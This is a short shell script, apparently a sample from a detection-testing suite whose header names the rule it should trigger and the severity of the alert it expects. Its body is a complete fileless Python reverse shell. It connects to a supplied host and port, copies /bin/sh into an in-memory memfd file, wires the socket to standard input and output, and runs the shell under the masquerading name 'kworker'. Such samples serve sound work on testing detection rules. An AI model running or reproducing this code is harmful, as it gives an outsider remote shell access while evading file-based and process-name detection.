#!/bin/sh
# @file python-memfd.sh
# @brief Python copies sh into an anonymous file in memory and runs it from there on a connection: no file of the shell is ever executed from disk.
# @author Santiago Caicedo
#
# source: fileless execution with memfd_create (ATT&CK T1620) applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: high
# also: X1

exec python3 -c 'import socket,os,sys
s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])))
m=os.memfd_create("",0)
with open("/bin/sh","rb") as f:
    data=f.read()
while data:
    data=data[os.write(m,data):]
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
os.execv("/proc/self/fd/%d"%m,["kworker","-i"])' "$1" "$2"
